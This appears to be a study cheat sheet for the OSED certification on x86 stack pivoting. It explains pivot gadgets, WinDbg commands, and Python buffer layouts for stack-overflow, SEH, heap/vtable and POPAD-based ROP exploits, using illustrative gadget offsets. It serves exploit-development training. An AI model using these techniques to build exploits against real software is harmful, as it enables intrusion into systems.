# 🔀 OSED x86 — Stack Pivoting Cheat Sheet

> **Goal:** make ESP point to **your ROP chain** so every `ret` pulls the next gadget from data you control.
> All examples are **32-bit x86, Intel syntax** (`instr dest, src`).
> Gadget offsets in the Python snippets are **illustrative only**. Replace them with your own `rp++` output.

---

## 📑 Table of Contents

1. [Why Stack Pivoting?](#-why-stack-pivoting)
2. [Quick Pivot Gadget Table](#-quick-pivot-gadget-table)
3. [Measuring the Distance to Your Chain](#-measuring-the-distance-to-your-chain)
4. [ESP-Relative Pivots (ADD / SUB / RETN)](#-esp-relative-pivots)
5. [Register-Based Pivots](#-register-based-pivots)
6. [Pivoting With a Controlled Register Offset](#-pivoting-with-a-controlled-register-offset)
7. [LEAVE ; RET (EBP Pivot)](#-leave--ret-ebp-pivot)
8. [Pivoting to the Heap](#-pivoting-to-the-heap)
9. [ROP NOP Sled (Imprecise Landing)](#-rop-nop-sled-imprecise-landing)
10. [SEH-Based Exploits](#️-seh-based-exploits)
11. [POPAD-Based Pivots](#-popad-based-pivots)
12. [Gadgets Ending in CALL / JMP](#-gadgets-ending-in-call--jmp)
13. [Debugging Checklist](#-debugging-checklist)

---

## 🧠 Why Stack Pivoting?

The ROP technique depends on our ability to **control the stack**.
In many vulnerabilities, ESP does **not** automatically point to our ROP chain, so we need to change it as our **first step**.

If we overwrite EIP when we don't control the stack, we're usually limited to **a single ROP gadget** to pivot. Any extra `ret` would pull an uncontrolled value from the stack, we'd lose control of EIP, and the application would crash.

```
EIP = pivot gadget ──► ESP now points to our buffer ──► ret ──► gadget 1 ──► gadget 2 ──► ...
       (ONE shot)
```

> 💡 In a **classic stack overflow** (saved return address overwritten), ESP usually already points into your buffer right after the overwrite, so **no pivot is needed**. Put the chain right after EIP and account for any `retn N`.

---

## 📋 Quick Pivot Gadget Table

| Gadget                                   | New ESP                         | Requirement                              |
|------------------------------------------|----------------------------------|------------------------------------------|
| `add esp, 0xNNNN ; ret`                  | `ESP + N`                        | Chain is **higher** on the stack         |
| `sub esp, 0xNNNN ; ret`                  | `ESP - N`                        | Chain is **lower** on the stack          |
| `retn 0xNNNN`                            | `ESP + 4 + N`                    | `[ESP]` must already be controlled       |
| `lea esp, [reg+offset] ; ret`            | `reg + offset`                   | `reg` near / inside your buffer          |
| `mov esp, reg ; ret`                     | `reg`                            | `reg` points to your buffer              |
| `xchg esp, reg ; ret` / `xchg reg, esp`  | `reg`                            | `reg` points to your buffer              |
| `push reg ; pop esp ; ret`               | `reg`                            | `reg` points to your buffer              |
| `pop esp ; ret`                          | `[ESP]`                          | `[ESP]` controlled                       |
| `leave ; ret`                            | `EBP + 4` (after `pop ebp`)      | EBP points to your buffer                |
| `add esp, reg ; ... ; ret`               | `ESP + reg`                      | You control `reg`                        |
| `sub esp, reg ; ... ; ret`               | `ESP - reg`                      | You control `reg`                        |
| `neg reg ; ret` → `add esp, reg ; ret`   | `ESP - reg`                      | No `sub` gadget available                |
| `popad ; ... ; jmp/call reg`             | `ESP + 0x20`, registers reloaded | Stack slots hold useful pointers         |

---

## 📏 Measuring the Distance to Your Chain

Before choosing a gadget, find **where ESP is** and **where your chain is** at the moment EIP is hijacked.

```
0:000> r esp                                   ; ESP at crash
0:000> s -b 0 L?80000000 41 41 41 41           ; find your buffer (or a unique pattern)
0:000> ? 0x0012fa40 - @esp                     ; distance from ESP to the buffer
Evaluate expression: 1592 = 00000638
0:000> dd esp L40                              ; look at what's around ESP
```

Then pick a pivot that **lands at or above** that distance and adjust your chain offset.

> ⚠️ **Alignment:** the distance must line up on a **4-byte boundary** with your chain. If you land 1–3 bytes off, every gadget address will be misaligned. Shift your chain inside the buffer to fix it.

---

## 📐 ESP-Relative Pivots

### `add esp, 0xNNNN ; ret`

Use this when your buffer is **higher** in memory than ESP (the most common case).

```python
# ESP at crash = 0x0012f408, chain at 0x0012fa40 -> distance 0x638
# found: add esp, 0x700 ; ret  (lands 0xC8 bytes inside the buffer)

buf  = b"A" * offset_to_eip
buf += p32(0x0101a + base)     # add esp, 0x700 ; ret
buf += b"B" * padding_to_land  # filler until ESP + 0x700
buf += rop_chain
```

> 💡 You rarely find the **exact** value. Choose an `add esp` that lands **inside** your buffer, then use [a ROP NOP sled](#-rop-nop-sled-imprecise-landing) or adjust the padding.

### `sub esp, 0xNNNN ; ret`

Use this when your chain sits **lower** in memory than ESP (e.g., earlier in the buffer).

```python
buf  = b"A" * pre
buf += rop_chain               # chain placed BEFORE the EIP overwrite
buf += b"C" * fill
buf += p32(0x0202b + base)     # sub esp, 0x400 ; ret
```

### `retn 0xNNNN`

`retn N` = `pop eip` then `ESP += N`.
It **skips** data, but the dword at `[ESP]` becomes the **next EIP**, so that slot must be controlled.

```python
rop += [
    0x0303c + base,     # retn 0x10
    0x0404d + base,     # next gadget (popped as EIP)
    0x41414141,         # \
    0x41414141,         #  | 0x10 bytes skipped
    0x41414141,         #  |
    0x41414141,         # /
    0x0505e + base,     # continues here
]
```

### 🆕 Example: two-step pivot

Your only gadget is a small `add esp, 0x20 ; ret`, but you control the data it lands on:

```python
buf += p32(0x0606f + base)     # EIP -> add esp, 0x20 ; ret
# ... 0x20 bytes later (still inside your buffer) ...
buf += p32(0x0707a + base)     # add esp, 0x800 ; ret   (big jump into the main chain)
```

---

## 🎯 Register-Based Pivots

Check every register at the crash: `r` in WinDbg. Any register that **points into your buffer** is a pivot candidate.

```
0:000> r
eax=0012fb10 ebx=00000000 ecx=0012fa40 edx=7c90e4f4 esi=00000000 edi=00000000
0:000> dd ecx L4          ; does ECX point to our data?
0012fa40  41414141 41414141 41414141 41414141   ✅
```

| Gadget                        | Notes                                   |
|-------------------------------|------------------------------------------|
| `mov esp, ecx ; ret`          | Cleanest                                 |
| `xchg esp, ecx ; ret`         | Same effect (ECX gets old ESP)           |
| `xchg ecx, esp ; ret`         | Same instruction, other operand order    |
| `push ecx ; pop esp ; ret`    | Common in compiled code                  |
| `lea esp, [ecx+0x10] ; ret`   | Lands 0x10 bytes into the buffer         |

### 🆕 Example: ECX points to the buffer start

```python
# ECX -> start of buffer at crash
buf  = rop_chain                       # chain at the very start (ECX points here)
buf += b"A" * (offset_to_eip - len(rop_chain))
buf += p32(0x0808b + base)             # push ecx ; pop esp ; ret
```

> ⚠️ After `push ecx ; pop esp ; ret`, the `ret` pops **the first dword at ECX**. So the **first gadget of your chain** must sit exactly where ECX points.

### 🆕 Example: `lea esp, [eax+0x40]` and an offset buffer

```python
# EAX -> 0x40 bytes BEFORE your chain
buf  = b"A" * 0x40
buf += rop_chain                       # ESP lands here
```

---

## ➕ Pivoting With a Controlled Register Offset

When you control a register's **value** (not a pointer), add it to ESP:

```nasm
add esp, reg ; ... ; ret
sub esp, reg ; ... ; ret
```

### No SUB gadget? Use `neg` + `add`

```nasm
neg reg ; ret              ; reg = -reg
add esp, reg ; ret         ; ESP = ESP - original reg
```

> ⚠️ This takes **more than one gadget**, so it only works when you **already control the stack** (e.g., after a first small pivot) or the register was set by the vulnerability itself.

### 🆕 Example: pivot back 0x600 bytes

```python
rop += [
    0x1111a + base,     # pop eax ; ret
    0x00000600,         #   (or use NEG trick if 0x00 is bad)
    0x4444d + base,     # neg eax ; ret         -> 0xFFFFFA00
    0x0909c + base,     # add esp, eax ; ret    -> ESP - 0x600
]
```

### 🆕 Example: null-free value for the offset

```python
rop += [
    0x1111a + base,     # pop eax ; ret
    0xFFFFFA00,         #   -0x600 directly (no null bytes)
    0x0909c + base,     # add esp, eax ; ret    -> ESP - 0x600
]
```

---

## 🧱 LEAVE ; RET (EBP Pivot)

```nasm
leave        ; mov esp, ebp ; pop ebp
ret          ; pop eip
```

So after `leave ; ret`:

| Step          | Effect                         |
|---------------|--------------------------------|
| `mov esp, ebp`| ESP = EBP                      |
| `pop ebp`     | EBP = `[EBP]`, ESP += 4        |
| `ret`         | EIP = `[EBP + 4]`, ESP += 4    |

> 💡 In many stack overflows you also overwrite the **saved EBP**. After the function epilogue, EBP = your value, so `leave ; ret` pivots ESP to any address you choose.

### 🆕 Example: saved EBP overwritten with a buffer address

```python
fake_stack = 0x0012fa40                # address of your chain (no ASLR on the stack in this target)

buf  = b"A" * offset_to_saved_ebp
buf += p32(fake_stack)                 # saved EBP -> fake stack
buf += p32(0x0a0ad + base)             # EIP -> leave ; ret

# at fake_stack:
#   +0x00  junk (popped into EBP)
#   +0x04  first gadget
#   +0x08  second gadget ...
```

> ⚠️ The **first dword** at the new ESP goes into **EBP**, not EIP. Put a junk value there, or an address you need in EBP later.

---

## 🗂 Pivoting to the Heap

In use-after-free or vtable bugs, a register often points to an **object you control** on the heap, and the stack is not yours at all.

```nasm
mov eax, [ecx]        ; eax = fake vtable (you control)
call dword [eax+0x8]  ; EIP = your pivot gadget
```

### 🆕 Example: `xchg eax, esp ; ret` through a fake vtable

```python
# EAX -> fake vtable / controlled object
fake  = p32(0x0b0be + base)   # +0x00  first gadget after pivot (EAX[0] becomes the next EIP)
fake += p32(0x0c0cf + base)   # +0x04  pop esi ; ret   (eats the pivot address at +0x08)
fake += p32(0x0d0d0 + base)   # +0x08  called entry = xchg eax, esp ; ret   (the pivot)
fake += rop_chain_rest        # +0x0C  ...
```

> ⚠️ The pivot gadget sits **inside** the data it pivots to (offset `+0x08`). Your chain must **jump over it**: make the gadget at `+0x04` a `pop r32 ; ret` so it eats the pivot address and continues at `+0x0C`.
> Also note `call` pushed a return address on the **old** stack, which no longer matters after the pivot.

---

## 🛷 ROP NOP Sled (Imprecise Landing)

When the pivot lands somewhere **inside** your buffer but not at an exact offset, fill the landing zone with the address of a `ret` (ROPNOP). Each `ret` moves ESP by 4 until it hits the real chain.

```python
ropnop = 0x25252 + base        # ret

buf  = b"A" * pre
buf += p32(ropnop) * 64        # 256-byte ROP sled (4-byte aligned!)
buf += rop_chain
```

> ⚠️ The sled only works if the landing is **4-byte aligned** with it. If the landing offset may vary by 1–3 bytes, there's no fix in the sled itself. Find a pivot that lands at a consistent offset.

---

## 🛡️ SEH-Based Exploits

In a classic SEH exploit (no DEP), you use `pop pop ret` to jump into **nSEH**. With **DEP**, the stack isn't executable, so you have to **pivot ESP back into your buffer** with the SEH handler gadget instead.

### Stack layout when your handler is called

| Address       | Value                                                |
|---------------|-------------------------------------------------------|
| `[esp+0x00]`  | Return address (into `ntdll!ExecuteHandler2`)         |
| `[esp+0x04]`  | `ExceptionRecord`                                     |
| `[esp+0x08]`  | `EstablisherFrame` → **your SEH record (nSEH)** 🎯    |
| `[esp+0x0C]`  | `ContextRecord`                                       |
| `[esp+0x10]`  | `DispatcherContext`                                   |

> ⚠️ Before calling the handler, ntdll **clears most general registers** (EAX, EBX, ESI, EDI are usually 0). Register-based pivots rarely work here. Rely on **ESP offsets** or on the **`EstablisherFrame`** pointer.

### SEH pivot options

| Gadget                                       | Notes                                                    |
|----------------------------------------------|-----------------------------------------------------------|
| `add esp, offset ; ret`                      | Most common: your buffer is a fixed distance above ESP     |
| `mov esp, reg ; ret`                         | If a register still points to your data                   |
| `xchg reg, esp ; ret`                        | Same idea                                                 |
| `call reg`                                   | If a register points to data you control                  |
| `mov reg, [ebp+0x0C] ; call reg`             | Other references to the SEH record (verify EBP in WinDbg) |
| `push reg ; pop esp ; ret`                   | If you control `reg`                                      |
| `mov reg, dword ptr fs:[0] ; ... ; ret`      | Set ESP indirectly via the SEH chain head                 |
| `pop r32 ; pop r32 ; pop esp ; ret`          | ESP = `EstablisherFrame` (your SEH record)                |
| `popad ; jmp edi` (and similar)              | When nothing else fits (see [POPAD](#-popad-based-pivots)) |

### 🆕 Example: `add esp, offset` from the handler

```
0:000> !exchain                         ; confirm your handler overwrite
0:000> bp 0x1003a2b4                    ; your add esp gadget
0:000> g
0:000> s -b esp L1000 41 41 41 41        ; find your buffer above ESP
0:000> ? 0x0012fd18 - @esp              ; distance = 0x0C10
```

```python
# found: add esp, 0x0E10 ; ret
buf  = b"A" * pre_pad
buf += p32(ropnop) * 0x40               # sled around the landing zone
buf += rop_chain
buf += b"C" * (offset_to_nseh - len(...))
buf += b"BBBB"                          # nSEH (unused with DEP)
buf += p32(0x1003a2b4)                  # SEH handler -> add esp, 0x0E10 ; ret
```

### 🆕 Example: `pop ; pop ; pop esp ; ret` → land on nSEH

ESP becomes `EstablisherFrame` (the address of your SEH record), so the chain starts **at nSEH**:

```python
buf += p32(0x2a2a1 + base)      # nSEH    -> pop r32 ; ret  (eats the handler dword below)
buf += p32(0x2b2b2 + base)      # handler -> pop r32 ; pop r32 ; pop esp ; ret  (the pivot)
buf += rop_chain                # chain continues right after the SEH record ✅
```

Flow:
```
handler: pop, pop, pop esp     -> ESP = &nSEH
ret                            -> EIP = [nSEH] = pop r32 ; ret
pop r32                        -> eats the handler address
ret                            -> first gadget of rop_chain
```

> 💡 The bytes after the SEH record need to hold **enough space** for the whole chain. If they don't, use the first gadgets there to pivot again (e.g., `sub esp, 0x800 ; ret`) back to the bigger part of the buffer.

### `fs:[0]` note

`fs:[0]` holds the head of the SEH chain. During dispatch, ntdll may register **its own** record first, so the head can point to ntdll's record and **its Next pointer** to yours. Verify with `dd fs:[0]` and `!exchain` while stopped at your gadget.

---

## 🔄 POPAD-Based Pivots

If no suitable gadgets exist, try the **POPAD ; JMP EDI** technique (or similar `popad ; jmp/call reg` endings).

`popad` loads registers **from the stack** and moves ESP by `0x20`:

| Stack slot     | Register loaded            |
|----------------|-----------------------------|
| `[esp+0x00]`   | EDI                         |
| `[esp+0x04]`   | ESI                         |
| `[esp+0x08]`   | EBP                         |
| `[esp+0x0C]`   | *(ESP, skipped)*            |
| `[esp+0x10]`   | EBX                         |
| `[esp+0x14]`   | EDX                         |
| `[esp+0x18]`   | ECX                         |
| `[esp+0x1C]`   | EAX                         |

### The idea

1. Find which stack slot holds a **pointer to your data**.
2. See which register `popad` loads it into.
3. Look for `popad ; ... ; jmp/call <that register>` or a second gadget that pivots with it.

### 🆕 Example: SEH + POPAD

At handler entry, `[esp+0x08]` = `EstablisherFrame` (pointer to your SEH record), and `popad` loads it into **EBP**.
So a gadget like:

```nasm
popad ; ... ; mov esp, ebp ; ... ; ret
popad ; ... ; leave ; ret            ; leave = mov esp, ebp ; pop ebp
```

pivots ESP to your SEH record in **one shot**.

> ⚠️ These combined gadgets are rare. Search for every `popad` gadget with `rp++ -r 8` and read what comes after it.

---

## 📞 Gadgets Ending in CALL / JMP

You can also try gadgets ending in `call dword [<some_address>]` or `jmp reg`, **if the call doesn't harm your state**.

| Ending          | Put this in the target               |
|-----------------|---------------------------------------|
| `jmp reg`       | Address of a `ret` (ROPNOP)           |
| `jmp [reg]`     | Pointer to a `ret`                    |
| `call reg`      | Address of a `pop r32 ; ret`          |
| `call [reg]`    | Pointer to a `pop r32 ; ret`          |

### 🆕 Example: pivot gadget ending in `call [eax]`

```nasm
mov esp, ecx ; call dword [eax]
```

```python
# ECX -> your buffer, EAX -> a dword you control that holds "pop esi ; ret"
# 1) mov esp, ecx       -> ESP = your buffer
# 2) call [eax]         -> pushes a return address ON YOUR NEW STACK
# 3) pop esi ; ret      -> pop eats it, ret takes the first gadget from your buffer ✅
```

> 💡 Because the `call` happens **after** the pivot, the pushed return address lands **on your new stack**. The `pop r32 ; ret` removes it cleanly.

---

## 🐞 Debugging Checklist

```
0:000> bp <pivot_gadget>          ; break on the pivot
0:000> g
0:000> r esp                      ; ESP before
0:000> t                          ; single-step the gadget
0:000> r esp                      ; ESP after: inside your buffer?
0:000> dd esp L10                 ; first dwords = your gadgets?
0:000> u poi(esp)                 ; disassemble the first gadget
0:000> !exchain                   ; SEH: confirm the overwritten record
0:000> dd poi(esp+8) L4           ; SEH: EstablisherFrame -> nSEH / handler
```

✅ ESP is inside your buffer
✅ ESP is 4-byte aligned with the chain
✅ `[ESP]` is your first gadget (or a ROPNOP sled)
✅ the chain has enough space after the landing point
✅ the pivot gadget's address has **no bad chars**

---

> 🎯 **Mindset:** a pivot is just one question. **Which value that I can reach (ESP + offset, a register, EBP, a stack slot) already points to my data?** Then find the gadget that moves it into ESP.
